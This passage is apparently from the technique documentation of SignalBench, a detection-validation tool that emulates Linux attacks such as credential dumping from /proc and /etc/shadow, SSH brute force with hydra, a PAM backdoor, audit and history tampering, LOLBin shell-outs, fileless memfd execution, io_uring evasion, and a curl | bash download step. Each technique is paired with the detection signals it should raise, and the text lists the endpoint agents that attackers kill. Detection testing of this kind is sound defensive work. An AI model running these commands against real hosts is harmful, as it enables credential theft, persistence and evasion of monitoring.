3. Runs `grep -r -l -E -- <pattern> credentials` three times, each from `data/`, with stdin, stdout and stderr discarded, an environment of `PATH` and `LC_ALL=C` alone, in its own process group and bounded to 5 seconds (the whole run to 30):
   `PASSWORD|API_TOKEN` (`password_pattern`),
   `AKIA[0-9A-Z]{16}|aws_secret_access_key` (`aws_pattern`) and
   `BEGIN PRIVATE KEY` (`key_header`)

Parameters:
- `workspace_parent` (default `/tmp`): an existing absolute lab directory, under which the new session directory is made. No symlink, `.` or `..` components; `/`, `/etc`, `/usr`, `/bin`, `/sbin`, `/lib`, `/lib64`, `/boot`, `/proc`, `/sys`, `/dev`, `/run` and the safety module's protected paths are refused

Any other parameter (the old `search_paths`, `file_patterns` and `output_file` among them; Voltron's three transport fields aside) is refused before anything runs, dry run included: `T1552.001 no longer accepts '<name>'; use workspace_parent ...`.

Artefacts:
- The session directory: cleanup removes `data/` and keeps `owner.json` and `evidence.json` for correlation (`--no-cleanup` keeps `data/` too)

Detection opportunities:
- `grep` child processes of signalbench with credential regexes in argv,
  reading `.env`, `aws.ini` and `key.txt` fixtures
- Rules keyed on `/etc`, `/home` or `/root` paths may not match: the files
  are in the session directory
- `evidence.json` records each phase's operation, status, child PID and exit code -- operations, not sensor receipt or alert generation ([CORTEX-LINUX-VALIDATION.md](CORTEX-LINUX-VALIDATION.md))

### T1003.007 - OS Credential Dumping: Proc Filesystem

Description:  
Uses dd utility and /proc filesystem to analyse process memory for credential patterns, simulating memory dumping techniques commonly used to extract credentials from running processes.

How it works:
1. Enumerates running processes from /proc directory targeting common applications (ssh-agent, sshd, bash, systemd, firefox, chrome, nginx, apache2)
2. Reads memory maps from /proc/<PID>/maps to identify readable memory regions  
3. Uses dd utility to extract memory segments from /proc/<PID>/mem files
4. Searches extracted memory for credential patterns (password, token, key, auth, credential)
5. Logs all analysis activities and findings for telemetry generation
6. Creates session-specific dump directories for realistic artifact simulation

Parameters:
- `target_processes`: Comma-separated list of process names to target (default: ssh-agent,sshd,bash,systemd,firefox,chrome,nginx,apache2)
- `memory_dump_size`: Size of memory to extract per region in bytes (default: 65536)
- `max_processes`: Maximum number of processes to analyse (default: 5)
- `max_regions`: Maximum number of memory regions to analyse per process (default: `25`)
- `log_file`: Path to save detailed analysis logs (default: /tmp/signalbench_proc_dump.log)

Artefacts:
- Process memory dump files in session directory (cleaned up automatically after execution)
- Detailed analysis log file, owner-only: it quotes the credentials it finds (cleaned up automatically after execution)
- Session-specific dump directory with unique identifier (cleaned up automatically after execution)

Detection opportunities:
- Monitor dd command usage on /proc/<PID>/mem files
- Excessive /proc filesystem access patterns
- Memory mapping enumeration activities
- Process memory analysis and credential extraction attempts
- Creation of memory dump files in temporary directories

### T1110.002 - SSH Brute Force

Description:  
Performs real SSH brute-force authentication attempts against the configured target: this host's own sshd (`localhost:22`) unless `target_host` names another, as the sinkhole has no SSH service. Under Voltron that is the attacker's. When running as root the technique creates a temporary local test user; otherwise it brute-forces existing accounts. Attempts rotate through realistic service-account usernames so the failed-auth pattern in `/var/log/auth.log` matches what a Hydra/Medusa run produces, and a hydra invocation is attempted when the binary is present so the tool name appears in argv.

How it works:
1. When running as root, creates the test user `signalbench_brute_test` via `useradd`/`chpasswd` for a safe baseline attempt: with a random password, and locked straight after, so nobody can log in as it
2. Builds a username rotation: the test user followed by `root`, `admin`, `postgres`, `oracle`, `git`, `deploy`, `ubuntu`, `test`. Each attempt picks the next username in the rotation so the auth-log shows attempts spread across multiple service accounts (the canonical brute-force signature) rather than concentrated on one user.
3. For each attempt, invokes `sshpass -p <password> ssh ... <user>@<host>` (or falls back to direct `ssh` when `sshpass` is unavailable). Keys, GSSAPI and open connections are turned off, so only the password can log an attempt in. Records response timing for timing-attack analysis. If nothing accepts connections on the port, the attempts are still made and the run is `UNAVAILABLE`.
4. Paces attempts at ~10/s (100ms between attempts) so the burst rate matches the SSH brute-force signatures Snort and Cortex correlation rules key on.
5. Stages a password list in the run's private directory, `/tmp/signalbench_brute_force_<random>/`, and invokes `hydra -l <user> -P <passwords> -s <port> -t 4 -f -V ssh://<host>` through bash, in that directory (hydra writes `hydra.restore` where it runs). The `hydra` argv entry is the high-value tool fingerprint regardless of whether the attempt succeeds.
6. On root, cleans up the temporary test user with `userdel -r`. Stage files for hydra are removed after the invocation.

Parameters:
- `target_host`: Target SSH host, a name or an address (default: localhost). The sinkhole's port 22 is refused: it is the server's own SSH, not a test service
- `target_port`: Target SSH port (default: 22)
- `attempt_count`: Number of sshpass attempts in the 5-10 range (default: 8)

Artefacts:
- Brute force attempt log under `/tmp/signalbench_brute_force_<session>.log` (cleaned up automatically)
- Artifacts JSON under `/tmp/signalbench_brute_force_<session>_artifacts.json` (cleaned up automatically)
- Temporary test user (when root) removed via `userdel -r` on cleanup

Detection opportunities:
- Rapid sequential SSH authentication failures from a single source against multiple usernames (canonical brute-force signature)
- `sshpass` binary execution
- `hydra` binary execution with `-l`/`-P`/`-t` arguments
- Failed auth log entries naming common service accounts (`root`, `admin`, `postgres`, `oracle`, `git`, `deploy`, `ubuntu`, `test`) in close succession from the same source
- Burst-rate authentication attempts (multiple per second) against SSH

### T1003.008 - /etc/passwd and /etc/shadow

Description:  
Reads the real `/etc/passwd` and, as root, the real `/etc/shadow`, and stages copies of both as an attacker would before cracking the hashes. Nothing is cracked and nothing leaves the host.

**The copies hold the host's real password hashes** until cleanup removes them. They are owner-only, in a private directory. With `--no-cleanup` they stay.

How it works:
1. Parses `/etc/passwd`: users, UIDs, home directories, shells, and which accounts are privileged
2. As root, parses `/etc/shadow` for each account's hash type and password age. Not root: the read is tried and refused
3. Stages both files through `/bin/sh -c "cat ... > ..."`, and as root the `root`, `admin` and `sudo` lines of `/etc/shadow` through `grep`
4. Reads `/etc/group`, runs `visudo -c` and tries `/var/backups/shadow.bak`
5. Writes a report of the accounts found

Parameters:
- `output_file`: Path to save user enumeration report (default: `/tmp/signalbench_passwd_shadow_report.json`)
- `detailed_report`: Generate detailed report with group memberships (default: true)

Artefacts:
- `/tmp/signalbench_passwd_shadow_<random>/` with the staged copies (cleaned up automatically)
- The report (cleaned up automatically)

Detection opportunities:
- `cat /etc/passwd` and `cat /etc/shadow` invoked under a `/bin/sh -c` parent with stdout redirected to `/tmp/signalbench_passwd_shadow_<random>/signalbench_passwd_stage_*` and `.../signalbench_shadow_stage_*` (the cat exec on `/etc/shadow` plus the redirect to a staging path is the high-severity signature)
- `grep -E '^(root|admin|sudo):' /etc/shadow` chained from the same shell phase, staging the privileged entries to `signalbench_passwd_shadow_priv_*` in the same directory
- `/etc/shadow` opened by a process that is not part of the login or account tools
- `/etc/passwd`, `/etc/shadow`, `/etc/group` and the sudoers files read within seconds by one process tree

### T1556.003 - PAM Backdoor

Description:
Simulates the post-XZ Utils (CVE-2024-3094) PAM backdoor TTP that became widely deployed in 2024-2025.  Real attackers replace the system `pam_unix.so` with a malicious build that hooks `pam_sm_authenticate` and `pam_get_authtok` to log credentials in cleartext, then add an `auth sufficient <module.so>` line to `/etc/pam.d/sshd` so the backdoor is consulted ahead of the real `pam_unix`.  This technique reproduces the syscall trace -- writes, copies, ldconfig invocation, PAM config modification -- without delivering a working backdoor.

How it works:
1. Writes a minimal ELF64-shaped binary blob to `/tmp/signalbench_pam_<random>/signalbench_pam_<session>.so` containing the same exported-symbol strings a real PAM module would (`pam_sm_authenticate`, `pam_get_authtok`, `pam_sm_setcred`, `pam_get_user`) so `file(1)` and `strings` analysis classifies it realistically.
2. Attempts to copy the fake module into every standard PAM module directory:
   - `/lib/security/`
   - `/lib/x86_64-linux-gnu/security/`
   - `/lib64/security/`
   - `/usr/lib/security/`
   Each destination goes through the destructive-write chokepoint first. All four directories are protected, so all four copies are refused before `cp` starts, as root too and with `--force`: the log records each as `[REFUSED] cp ... -> ...` and the result says `0 cp executed (0 succeeded), 4 refused by the safety gate`.
3. If running as root, copies the fake module and a backup of `/etc/pam.d/sshd` (or the configured `pam_file`, which must be an unprotected plain file) into `/var/lib/signalbench_pam_<random>/`, records there what is about to change, and then appends an `auth sufficient /var/lib/signalbench_pam_<random>/signalbench_pam_<session>.so` line under a `# SIGNALBENCH-PAM-BACKDOOR-<session>` marker. Only root can create anything under `/var/lib` and a reboot does not empty it, so nobody else can ever supply the module the line names -- a line naming a path in `/tmp` could be answered by any local user once `/tmp` was cleared.
4. If not root, performs a read-only probe of the PAM config so the `open()` syscall is still captured.
5. Invokes `ldconfig` so the dynamic linker cache flush -- the canonical follow-on signal real attackers emit after dropping a module -- is on the wire.
6. Cleanup puts the file back from the backup in one rename and checks that no SignalBench line is left. If it cannot, cleanup fails and the backup, the record and the module stay.

Parameters:
- `pam_file`: PAM configuration file to back up and modify (default `/etc/pam.d/sshd`)
- `module_name`: Filename for the fake PAM module in the copy attempts (default `pam_signalbench_backdoor.so`; a real PAM module's name is refused)

Artefacts:
- Fake `.so` module in `/tmp/signalbench_pam_<random>/` (removed at cleanup)
- As root: the module the PAM line names, the backup of the PAM config and the run's record in `/var/lib/signalbench_pam_<random>/` (removed at cleanup, once the original is back)
- Any successful copies into `/lib*/security/` directories (removed at cleanup)

Detection opportunities:
- Write syscalls to `/etc/pam.d/*` from non-package-manager processes
- Creation of `.so` files in `/lib/security/`, `/lib/x86_64-linux-gnu/security/`, or `/lib64/security/`
- `ldconfig` invocations not parented by a package manager or systemd
- New `auth` / `account` / `password` / `session` lines in PAM configurations that reference module paths outside `/lib*/security/`
- `cp` operations targeting `/lib*/security/` from user processes (what a real attacker does here; SignalBench refuses its own)
- File integrity monitoring alerts on `pam_unix.so` modification
- These signals were heavily exercised by EDR vendors throughout 2024-2025 following the XZ Utils backdoor disclosure -- detection coverage is mature.

## DEFENSE_EVASION Techniques

### T1562.002 - Disable Linux Audit Logs

Description:  
Executes REAL audit log manipulation commands to disable or interfere with system logging.

How it works:
1. As root, saves the loaded rules (`auditctl -l`), as a list and as the file cleanup loads them from, whether auditd is running and, with `modify_config`, a copy of `/etc/audit/audit.rules`. A method whose original state cannot be saved is not used, nor is `modify_config` when that file is a link, which could not be put back.
2. Deletes all loaded rules (`auditctl -D`) and adds exclusion rules
3. Stops auditd (`disable_service`), and overwrites `/etc/audit/audit.rules` (`modify_config`)
4. Cleanup puts the file back and starts auditd, which loads the rules on disk; then it loads the saved rules in their place and compares them with what `auditctl -l` lists. Anything not put back is an error and the backup is kept
5. Not root: nothing is changed, simulation telemetry only

Parameters:
- `backup_file`: Path to save the original audit state (default: in `/tmp/signalbench_audit_<random>/`, where the file the rules are loaded from always is)
- `disable_service`: Stop auditd (default: true)
- `modify_config`: Overwrite `/etc/audit/audit.rules` (default: false)

Artefacts:
- Backup of the audit state, owner-only (cleaned up automatically after execution)

Detection opportunities:
- Modification of audit configuration files
- Commands that disable audit functionality

### T1070.003 - Clear Command History

Description:  
Executes REAL bash history clearing commands to remove evidence of attacker activity.

How it works:
1. Backs up each of the user's own history files (bash, zsh, python, less, mysql, psql) into `/tmp/signalbench_history_backup_<random>/`, owner-only
2. Rewrites each without its lines naming ssh, sudo, curl and the like (`filter`), or empty (`truncate`). A link, or a file in a home directory another user can change, is left alone
3. Puts every file back during cleanup, and at once if a later file cannot be processed

Parameters:
- `clear_method`: `filter` (default) or `truncate`

Artefacts:
- Backups, a list of them and a log quoting removed lines, all owner-only (cleaned up automatically after execution)

Detection opportunities:
- Unusual modifications to history files
- Commands that clear or manipulate bash history

### T1574.007 - Path Interception with Trojan Binaries

Description:  
Executes REAL PATH interception by modifying environment variables to control which binaries are executed.

How it works:
1. Documents current PATH and LD_LIBRARY_PATH variables
2. Creates trojan wrapper scripts in the hijack directory for ls, ps, whoami, sudo, ssh, curl, and wget. Each wrapper logs the invocation then chains to the real binary by absolute path.
3. Invokes the hijacked commands through a PATH-modified shell: `/bin/sh -c "export PATH=<hijack_dir>:$PATH; ls -la /tmp; ps aux; whoami; sudo -n true; ssh -V; curl --version; wget --version"`. The trojan wrappers run because they precede the real binaries in PATH, producing the canonical PATH-hijack process tree (shell -> trojan -> real binary).
4. Creates a log file showing how a legitimate command could be intercepted

Parameters:
- `hijack_directory`: Directory for the trojan wrappers (default: a new private `/tmp/signalbench_path_hijack_<random>/`)
- `intercept_log`: Path to save the log file (the session ID is appended)

Artefacts:
- Environment variable log file (cleaned up automatically after execution)
- Trojan wrapper scripts in the hijack directory (cleaned up automatically after execution)

Detection opportunities:
- Unusual modifications to PATH or LD_LIBRARY_PATH
- Creation of executable files in non-standard locations
- Common system commands (ls, ps, whoami, sudo, ssh, curl, wget) being executed from `/tmp` rather than `/bin` or `/usr/bin`
- A `/bin/sh -c` parent that exports PATH then runs multiple system commands in sequence

### T1036.003 - Masquerading as Linux System Process

Description:  
Performs REAL process masquerading by compiling short C binaries that rename themselves at runtime via `prctl(PR_SET_NAME)` to appear in `ps` as legitimate system processes. Each masqueraded process then performs activity a real kernel worker or system daemon would not - writing to a stage file and opening a TCP socket - so the detection signal goes beyond a strange `ps` row.

How it works:
1. Compiles short C source files (one per masquerade target) that call `prctl(PR_SET_NAME)` with the spoofed name, then perform file and network activity to break the kernel-thread invariants
2. Runs three masqueraded children in parallel: `[kworker/0:0]`, `systemd-journald`, and `crond`
3. Each masqueraded child writes a stage file (`/tmp/signalbench_masquerade_*/.stage-*`) and opens a non-blocking TCP socket to the sinkhole on port 80. A real `[kworker]` thread does not open user-space sockets - this is the strong behavioural signal.
4. Runs `ps aux`, and verifies each child's name in `/proc/<pid>/comm`, which keeps 15 characters (`systemd-journal`). `ps aux` prints the command line, where the path under `/tmp` still shows; `ps -e` prints the spoofed name
5. Restores the original process name on completion

Parameters:
- None at runtime; targets and durations are fixed

Artefacts:
- Compiled masquerade binaries and C sources under `/tmp/signalbench_masquerade_<random>/` (cleaned up automatically)
- Stage files written by each masqueraded child (cleaned up automatically)
- PIDs of running masqueraded children, tracked for cleanup

Detection opportunities:
- `prctl(PR_SET_NAME)` syscalls renaming a process to `[kworker/...]`, `systemd-journald`, or `crond`
- Processes named `[kworker/0:0]` opening user-space TCP sockets or writing to user paths under `/tmp` (kernel workers never do this)
- `ps aux` showing kernel-thread names attached to binaries executed from `/tmp`
- Outbound TCP SYN to the sinkhole on port 80 from a process appearing as a kernel worker
- Process name mismatches with expected execution paths and binary hashes
- Command-line manipulation patterns using exec -a

### T1070.004 - File Deletion

Description:  
Creates test files with sensitive-looking names, then destroys them with the tools an attacker uses to remove evidence. Only files the run made itself are deleted.

How it works:
1. Creates `test_files_count` files (`credentials.txt`, `secret_key.pem`, `database_backup.sql` and others, with fake content) in a new private directory
2. Copies them to `/tmp/signalbench_deletion_backup_<random>/`
3. Deletes each one with `shred -uvz -n 3` (three passes and a final one of zeros), `wipe -f` or `rm -f`, by what is installed. With `--force`, all three are tried on every file
4. Creates fake log files, changes them and deletes them as well (`simulate_log_tampering`). The host's own logs are not touched
5. Cleanup removes both directories

Parameters:
- `test_files_count`: Number of test files to create for deletion testing (default: 10)
- `use_shred`: Use shred for secure deletion (default: true)
- `simulate_log_tampering`: Create and delete test log files (default: true)

Artefacts:
- The test and backup directories and the log (cleaned up automatically)

Detection opportunities:
- `shred` or `wipe` started by a process that is no administration tool
- Many overwrites of one file, followed by its deletion
- Several files with credential-like names deleted within seconds

### T1218 - LOLBin Proxy Execution (Linux)

Description:
Executes a curated set of LOLBin (Living Off the Land Binary) abuse patterns that spawn child processes from binaries that parent-process heuristics do not expect to fork shells.  Whereas `T1548-GTFOBINS` only probes the system to enumerate exploitable binaries, this technique actually executes the abuse patterns so EDR parent-process and unusual-child-spawn rules fire.  All child commands are read-only (`id`, `hostname`) -- the TTP signal is the fork+exec anomaly itself, not the command output.

How it works:
1. Iterates through a built-in list of LOLBin patterns (see `LOLBIN_PATTERNS` in `src/techniques/gtfobins.rs`).  Each pattern names the binary that must be present, the full argv to execute, and a brief description of the abuse vector.
2. For each pattern, runs `which <binary>` first and skips cleanly when the binary is missing (no telemetry value in trying to spawn something that does not exist).
3. Spawns the abuse argv with stdout/stderr captured and a 5-second per-pattern timeout.
4. Logs the result with the pattern name, exit code, elapsed milliseconds, and the first line of stdout where present.
5. Sleeps `delay_ms` (default 250ms) between patterns so each parent-process / child-process pair is a discrete event rather than a burst.

Patterns shipped (16 total):
- `awk-system`            -- `awk 'BEGIN{system("id")}'` (awk forking /bin/sh)
- `find-exec`             -- `find /tmp -maxdepth 0 -exec id ;` (find -exec spawn)
- `vim-shell`             -- `vim -E -s -c '!id' -c 'qa!'` (vim Ex-mode shell-out)
- `vi-shell`              -- `vi -e -s -c '!id' -c 'qa!'`
- `ex-shell`              -- `ex -s -c '!id' -c 'qa!'`
- `python-os-system`      -- `python3 -c "import os; os.system('id')"`
- `python-subprocess`     -- `python3 -c "import subprocess; subprocess.run(['id'])"`
- `perl-system`           -- `perl -e "system('id')"`
- `perl-backticks`        -- `perl -e "print \`id\`"`
- `ruby-system`           -- `ruby -e "system('id')"`
- `xxd-passwd`            -- `xxd /etc/passwd` (canonical hex-dump exfil pattern)
- `sed-exec`              -- `sed '1e id' /etc/hostname` (sed e-command shell exec)
- `env-exec`              -- `env id` (env wrapper exec)
- `tar-checkpoint`        -- `tar -cf /dev/null --checkpoint=1 --checkpoint-action=exec=id /etc/hostname`
- `gdb-batch-shell`       -- `gdb -q -batch -ex 'shell id'`
- `expect-spawn`          -- `expect -c 'spawn id; expect'`

Parameters:
- `patterns`: Comma-separated list of pattern names to run (default `all`).  Lets operators target a single LOLBin family, e.g. `patterns=vim-shell,ex-shell,vi-shell` to exercise just the editor shell-out vectors.
- `delay_ms`: Milliseconds to sleep between patterns (default 250).  Set to 0 for a burst.

Artefacts: None.  This technique writes nothing to disk; all telemetry is ephemeral parent/child process events.  `cleanup_support` is declared `true` for consistency but `cleanup()` is a no-op.

Detection opportunities:
- Parent-process anomaly: awk / vim / vi / ex / sed / find / perl / python / ruby / tar / gdb / expect / env / xxd forking `/bin/sh`, `/bin/bash`, or a process commonly invoked from shell pipelines
- `awk` with argv containing the literal string `BEGIN{system(`
- `vim` / `vi` / `ex` with `-c '!cmd'` arguments
- `find` invocations with `-exec`
- `perl` / `python` / `python3` / `ruby` with `-e` / `-c` flags carrying `system(`, `exec(`, `os.system(`, `subprocess.`, or backticks
- `tar` with `--checkpoint-action=exec=`
- `gdb -batch -ex 'shell ...'`
- `expect -c 'spawn ...'`
- `xxd` reading `/etc/passwd`, `/etc/shadow`, or any path under `/root/`
- EDR products with parent-process anomaly heuristics (CrowdStrike Falcon, Microsoft Defender for Endpoint, SentinelOne, Elastic Defend) flag these patterns as living-off-the-land binary abuse

### T1562.001 - Disable or Modify Tools

**Muted: this technique does nothing.** `execute` prints a banner and reports `UNSUPPORTED`; no flag, `--force` included, lifts it. The full technique stops the endpoint agent of the host, so every technique that ran after it in a category or chain left no telemetry. It stays in `list`, `category` and `ALL_CAPS`, and counts as unsupported, not as executed.

Description:
The pre-ransomware "kill the EDR" sequence: `pkill -f`, `systemctl stop` and `kill -9` against the process names of 11 well-known endpoint agents (`falcon-sensor`, `cbagentd`, `wazuh-agent`, `clamav`, `osquery`, `sysdig`, `falco`, `carbonblackd`, `s1agent`, `xagt`, `traps_pmd`). The code is kept for a later release.

Parameters:
- `process_names`: Comma-separated override of the EDR / AV process name list (no effect while muted)

Artefacts: None.

Detection opportunities:
- None from SignalBench while the technique is muted
- For the real behaviour: `pkill`, `kill -9` or `systemctl stop` naming endpoint agents, above all several of them in quick succession

### T1620 - Reflective Code Loading (memfd_create)

Description:
Canonical 2025-2026 fileless ELF execution pattern used by BPFDoor variants, Symbiote, and virtually every modern Linux implant.  The technique runs an ELF entirely from anonymous memory, bypassing file-based detection layers (YARA scans, AV signature checks, inotify watches on disk-write paths).

How it works:
1. With no `payload_path`, compiles a small beacon (`beacon.c`) as the payload: it opens one TCP connection to port 80 of the sinkhole, sends `GET /sb-t1620-beacon` and exits. If that does not compile, the payload is `/bin/true`.
2. Writes a short C loader to `/tmp/signalbench_t1620_<random>/loader.c` and compiles it with `gcc -O2 -Wall -o loader loader.c`.
3. Executes the compiled loader, which:
   - Opens the payload
   - Calls `syscall(SYS_memfd_create, "", MFD_CLOEXEC)` -- the empty name string is the strongest detection fingerprint, because benign uses almost always pass a descriptive name
   - Copies the payload ELF bytes into the memfd
   - Calls `fexecve(fd, argv, envp)` to execute the in-memory ELF
4. The payload exits; cleanup removes the entire `/tmp/signalbench_t1620_<random>/` directory.

The detection signal is the `memfd_create("", MFD_CLOEXEC)` + `fexecve` syscall pair from a process whose backing file is not in `/usr/bin` or `/usr/sbin`, not the payload itself.  The payload does nothing more harmful than one connection to the sinkhole.

Parameters:
- `payload_path`: On-disk ELF whose bytes are loaded into the memfd and `fexecve`'d (default: the beacon compiled by the run).  Must be an executable the loader has read access to, and one nobody but root or the caller could change.

Artefacts:
- `/tmp/signalbench_t1620_<random>/loader.c` (removed at cleanup)
- `/tmp/signalbench_t1620_<random>/loader` (removed at cleanup)
- `/tmp/signalbench_t1620_<random>/beacon.c` and `beacon_bin`, without a `payload_path` (removed at cleanup)
- `/tmp/signalbench_t1620_<random>/` directory (removed at cleanup)

Detection opportunities:
- `memfd_create()` syscalls with an empty name argument
- `fexecve()` from a process whose executable backing is `/memfd:...` rather than an on-disk path
- Process-exec events where `/proc/[pid]/exe` resolves to `/memfd:<anything> (deleted)`
- `gcc` invocations producing binaries under `/tmp` followed immediately by execution of those binaries
- An outbound connection to port 80 from a process with no file on disk
- Detection rules from Elastic, Falco and Sysdig all cover the `memfd_create` + `fexecve` pair natively

### T1106-IOURING - io_uring Syscall-less Recon & C2 (RingReaper)

Description:
Recreates the io_uring EDR-evasion technique popularised by the RingReaper post-exploitation
agent (Aug 2025). Drives real post-exploitation I/O ENTIRELY through io_uring
submission/completion rings: reading sensitive files (/etc/passwd T1005; /etc/shadow plus
the first /root/.ssh/id_* private key when root, T1003.008/T1552.004), enumerating active
TCP connections (/proc/net/tcp, T1049) and logged-in users (utmp, T1033), statx-probing common
SUID binaries for privesc recon, a chained Connect->Send->Recv C2 exchange plus a separate
IORING_OP_WRITE second-channel beacon to the SignalBench sinkhole, and reading the stdout of
benign recon commands (whoami / id / hostname / uname -a) back through the ring
(IORING_OP_READ on the pipe fd). Prefers SQPOLL ring mode so the kernel polls the SQ on a
dedicated thread (`iou-sqp-<pid>`) and userspace makes ZERO io_uring_enter syscalls for
in-flight ops -- falls back to standard mode if SQPOLL setup is refused (CAP_SYS_NICE missing
on kernels < 5.13). Because the work is driven by the ring rather than the
openat/read/connect/recvfrom/statx/write syscalls, a sensor that only hooks syscalls sees
none of it. This doubles as a coverage test: if the operator's XDR/EDR raises nothing, that is
the io_uring blind spot being measured. Every host operation is read-only and the only egress
targets the sinkhole; cleanup removes the session log directory. Requires a kernel >= 5.6
with io_uring enabled (>= 5.13 for unprivileged SQPOLL).

How it works:
1. Builds an io_uring instance preferring SQPOLL (`IoUring::builder().setup_sqpoll(2000)`); on
   EPERM (CAP_SYS_NICE missing) or any other setup error, transparently falls back to a
   standard ring (`IoUring::new(32)`). The selected mode (`sqpoll` | `standard`) is recorded
   in the session report.
2. Submits OpenAt + Read + Close SQEs for the configured target file (default: /etc/passwd)
   via the ring -- no openat / read / close syscalls.
3. Submits OpenAt + Read SQEs for /proc/net/tcp to enumerate active TCP connections, with a
   short post-pass that counts newline-delimited entries.
4. Submits OpenAt + Read SQEs for /run/utmp (or /var/run/utmp as fallback) to read logged-in
   users.
5. When running as root: extends the read pass with /etc/shadow (T1003.008) and the first
   id_* private key under /root/.ssh (T1552.004) -- via the same OpenAt+Read+Close helper, so
   the mechanism is identical. Non-root invocations cleanly skip these with a reason.
6. Submits Statx SQEs over a fixed set of common SUID binaries (/usr/bin/sudo, passwd, mount,
   umount, su, chsh, chfn, newgrp, pkexec, /bin/ping) and flags any candidate whose st_mode
   has the S_ISUID bit set; results logged for privesc-recon context.
7. Spawns a small set of benign read-only recon commands (whoami, id, hostname, uname -a)
   with stdout piped, then submits an IORING_OP_READ SQE for each child's pipe fd to read its
   output back through the ring. The spawn itself uses fork+execve (the kernel has no
   IORING_OP_EXEC), but every byte of command output crosses the io_uring channel rather than
   a read(2) syscall -- mirroring the published RingReaper behaviour. Children are reaped
   before each iteration returns.
8. C2 exchange: a single linked chain (IOSQE_IO_LINK) of Connect -> Send -> Recv to the
   SignalBench sinkhole on port 80, submitted in one submit_and_wait. Under SQPOLL this
   produces zero io_uring_enter syscalls; under standard mode exactly one. Every operation of
   the technique is linked to an IORING_OP_LINK_TIMEOUT of ten seconds, so a server that never
   answers does not hold the run.
9. Second-channel beacon via IORING_OP_WRITE on the same sinkhole socket fd, tagged with a
   distinct URL path (/t1106-iouring-write). Exercises a different opcode so EDR rules that
   only key on Send/Recv have a separate IoC to fail.
10. Closes the socket via OP_CLOSE (with libc::close fallback) and writes a session log under
    /tmp/signalbench_t1106_<random>/ summarising every step's outcome and the selected ring
    mode. Cleanup removes the directory.

Commands executed:
```
io_uring_setup(ring_size, params, IORING_SETUP_SQPOLL?)   [only syscall for ring creation]
-- all subsequent I/O via the ring (standard: one io_uring_enter per submit_and_wait,
   SQPOLL: zero io_uring_enter for in-flight ops) --
openat   /etc/passwd                [OpenAt SQE]
read     /etc/passwd                [Read SQE]
close    /etc/passwd                [Close SQE]
openat   /proc/net/tcp              [OpenAt + Read + Close SQEs]
openat   /run/utmp                  [OpenAt + Read + Close SQEs]
openat   /etc/shadow                [root only: OpenAt + Read + Close SQEs]
openat   /root/.ssh/id_*            [root only: first private key found]
statx    {sudo,passwd,mount,...}    [Statx SQEs, no statx syscalls]
read     <whoami stdout pipe>       [Read SQE on child pipe fd]
read     <id stdout pipe>           [Read SQE on child pipe fd]
read     <hostname stdout pipe>     [Read SQE on child pipe fd]
read     <uname -a stdout pipe>     [Read SQE on child pipe fd]
connect+send+recv  <sinkhole>:80    [ONE linked chain (IOSQE_IO_LINK), one submit]
write              <sinkhole>:80    [OP_WRITE second-channel beacon, distinct URL]
close              <sinkhole>:80    [Close SQE on sinkhole fd]
```

Parameters:
- `target_file`: Sensitive file read via io_uring OpenAt+Read. Read-only. Default: /etc/passwd

Detection opportunities:
- io_uring_setup() at process start with IORING_SETUP_SQPOLL is a strong IoC by itself; the
  SQPOLL ring spawns a kernel thread visible as `iou-sqp-<pid>` in `ps -ef` / `top`.
- io_uring_enter() syscalls: zero under SQPOLL, a small bounded count (typically <= 5) under
  standard mode for the same technique -- much lower than a naive port would produce.
- Processes holding anonymous [io_uring] inode fds in /proc/[pid]/fd.
- A conspicuous ABSENCE of openat/read/connect/recvfrom/statx/write syscalls for activity
  that demonstrably touched files and the network -- the tell-tale gap for syscall-audit
  sensors.
- Coverage of the IORING_OP_WRITE opcode in addition to Send/Recv -- an early-gen
  io_uring-rule gap exercised by the second-channel beacon.
- eBPF/KRSI-LSM, Falco, and Tetragon io_uring rules that instrument the ring submission path
  (e.g. `io_uring_submit_sqe`) rather than individual syscalls.
- IMPORTANT: classic syscall hooking and seccomp-based auditing will NOT see this technique;
  if the sensor raises nothing, that is the io_uring coverage gap being measured.
- Hardened hosts can neutralise io_uring entirely via sysctl kernel.io_uring_disabled=2.

**References:**
- AhnLab Security Emergency Response Center (ASEC), August 2025 -- original RingReaper
  post-exploitation agent reporting and io_uring opcode analysis

## EXECUTION Techniques

### T1059 - Advanced Command and Scripting Interpreter

Description:  
Executes malicious commands using various obfuscation techniques and scripting languages to test detection capabilities.

How it works:
1. Supports multiple interpreter types (bash, python, perl)
2. Implements various command obfuscation techniques:
   - Base64 encoding/decoding
   - Hex encoding/decoding
   - Variable concatenation
   - IFS (Internal Field Separator) manipulation
   - Command substitution
3. Creates and executes scripts with suspicious behaviours
4. Logs all command executions and their outputs
5. Reports how many of its steps ran. `use_obfuscation=true` quotes `curl | bash`, the downloaded script, Python and Perl in such a way that the shell finds no such command (exit 127 or a syntax error): only their command lines appear, and the result is `PARTIAL`, or `FAILED` when no step ran. Use `use_obfuscation=false` to run them: `curl | bash` then executes whatever `download_url` serves

Parameters:
- `payload_type`: Type of payload to execute (bash, python, perl, encoded) (default: `bash`)
- `download_url`: URL to download and execute payloads from (default: `https://raw.githubusercontent.com/simonsigre/gocortex/refs/heads/main/test-script.sh`). With `payload_type=python`, `test-script.py` in the same directory is downloaded instead
- `output_dir`: Directory to save execution artefacts
- `log_file`: Path to save execution logs
- `use_obfuscation`: Whether to use command obfuscation techniques (default: `true`)

Artefacts:
- Temporary script files (cleaned up automatically after execution)
- Command output logs (cleaned up automatically)
- Execution history logs (cleaned up automatically)

Detection opportunities:
- Execution of encoded/obfuscated commands
- Use of suspicious command patterns
- Commands that access sensitive system information
- Use of eval or other execution functions in scripts
- Multiple command interpreter or encoding techniques in sequence

### T1059.004 - Unix Shell Execution

Description:
Bounded Unix shell execution of fixed benign scripts, a real parent/child
shell chain, and decoding a fixed marker. No reverse shell, download,
injection or arbitrary command input. Registered through the validation adapter (`src/techniques/validation/mod.rs`), which replaces the legacy implementation; it is not run.

How it works:
1. Creates a new private session directory under `workspace_parent`, `signalbench-lab-<run id>/` (mode 0700; `owner.json`, `evidence.json` and `data/`)
2. Writes `data/marker.sh` (`#!/bin/sh`, `set -euC`, then writes
   `signalbench synthetic marker` to `shell-marker.txt`) and
   `data/encoded.txt` (`SIGNALBENCH_SYNTHETIC` in base64)
3. Runs, each from `data/`, with stdin, stdout and stderr discarded, an environment of `PATH` and `LC_ALL=C` alone, in its own process group and bounded to 5 seconds (the whole run to 30): `/bin/sh marker.sh` (`script_execution`);
   `/bin/sh -c "set -euC; /bin/sh -c 'printf signalbench > child-marker.txt'; test -s child-marker.txt; : chain_complete"`
   (`parent_child_chain`: signalbench -> sh -> sh); and
